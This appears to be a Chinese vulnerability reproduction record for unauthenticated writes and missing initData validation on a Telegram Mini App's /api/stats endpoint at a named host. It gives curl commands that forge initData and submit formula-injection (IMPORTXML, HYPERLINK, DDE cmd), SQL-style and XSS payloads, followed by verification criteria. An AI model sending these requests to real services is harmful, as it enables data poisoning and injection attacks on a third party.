# Telegram Mini App /api/stats 零鉴权写入 + initData 完全不校验

## 1. 前置条件

- 目标 443 可达，零账号 / 零 Cookie / 零 Token。
- **必须直连**：`curl --noproxy '*'`。本机默认代理对这类 TMA 域名常回 502，是最常见假阴性。
- 不需要真的 Telegram 客户端，也不需要能算出 initData 的 HMAC——服务端根本不验。

> 主机名说明：本条记录的原始 host 中段被平台脱敏器替换（形如 `2change-tma.ve…l.app`），按前后缀还原为 `2change-tma.vercel.app`。复现时以任务内实际 DNS 为准。

## 2. 复现（四发，顺序不能省）

```bash
H='https://2change-tma.vercel.app'; J='Content-Type: application/json'

# ① 匿名最小请求
curl -sS -k --noproxy '*' -X POST "$H/api/stats" -H "$J" --data '{"event":"open"}'
#   → 200 {"ok":true,"event":"open"}

# ② 伪造 initData（空 hash）
curl -sS -k --noproxy '*' -X POST "$H/api/stats" -H "$J" --data '{
  "event":"lead","src":"probe","details":"empty_hash",
  "initData":"auth_date=1794492800&user=%7B%22id%22%3A555000111%7D&hash=",
  "user":{"id":555000111,"first_name":"InitData"}}'
#   → 200 {"ok":true,"event":"lead"}

# ③ 注入型字段原样通过
curl -sS -k --noproxy '*' -X POST "$H/api/stats" -H "$J" --data '{
  "event":"open",
  "src":"=IMPORTXML(\"http://127.0.0.1:1/\",\"//a\")",
  "details":"=1+1",
  "country":"=HYPERLINK(\"http://poc.example/x\",\"click\")",
  "user":{"id":"1 OR 1=1","first_name":"<script>alert(1)</script>"}}'
#   → 200 {"ok":true,"event":"open"}

# ④ 对照（必须做）
curl -sS -k --noproxy '*' "$H/api/stats?key=stats"
#   → 401 {"ok":false,"error":"bad_key"}                 ← 读侧有 key
curl -sS -k --noproxy '*' -X POST "$H/api/stats" -H "$J" --data '{"event":"zzz_not_real"}'
#   → 500 {"ok":false,"error":"unknown_event"}            ← 处理器确实在做业务校验
```

## 3. 判据

成立（需同时满足）：

1. 无任何鉴权头（无 Cookie / 无 Authorization / 无 API Key）即 `200 {"ok":true,...}`；
2. initData 矩阵全绿——**6 组至少覆盖**：自签合法格式 hash、空 hash `hash=`、无 hash、篡改 `user.id=1(Admin)`、`auth_date` 过期 30 天、全零 hash，全部 200 且 `ok:true`；
3. 对照组成立：
   - `GET /api/stats?key=stats` → 401 `bad_key`（读侧有 key，写侧无，说明是**读写鉴权不对称**的设计缺陷，不是全站鉴权失效）；
   - `{"event":"zzz"}` → 500 `unknown_event`（说明路由真实存在、处理器在跑 event 白名单，排除「404/桩页误判」）；
   - 同项目 `/api/lead` 对同样 6 组伪造 initData 回 `{"ok":true,"verified":false,"clientOk":false}`——它有校验标识位，`/api/stats` 连标识位都没有。

不成立：

- 加了 initData 校验后，响应里会出现 `verified` 之类的标识位或直接 401/403；
- 回 HTML / 404 / 502 → 打错子域或走了代理。

## 4. event 白名单

`open` / `lead` / `country` / `manager` / `calc`。其余返回 `{"ok":false,"error":"unknown_event"}`（HTTP 500，业务错误用了 500 状态码，可顺带当路由存在性判据）。

## 5. 影响边界

- **已证实**：未认证第三方可无限量污染客户漏斗统计、伪造任意 `user.id`（含伪造管理员 id 1）、写入任意长度的任意内容。
- **未证实（不要当已证实引用）**：`=IMPORTXML(...)` / `=HYPERLINK(...)` / `=cmd|' /C calc'!A0` 这类值原样通过，存在「后端把字段写进 Google Sheet / 导出 Excel 时触发公式注入」的**嫌疑**，但本轮未取得落库后端与公式执行的直接证据。

## 6. 常见失败原因

1. 走了代理 → 502 或响应被改写，全部字段看起来「被过滤了」。
2. 打的是主站而不是 TMA 子域 → 404/HTML。
3. 只发了一条 `{"event":"open"}` 就下结论 —— 必须做 `key` 与 `unknown_event` 两条对照，否则无法区分「接口设计为公开」与「鉴权漏挂」。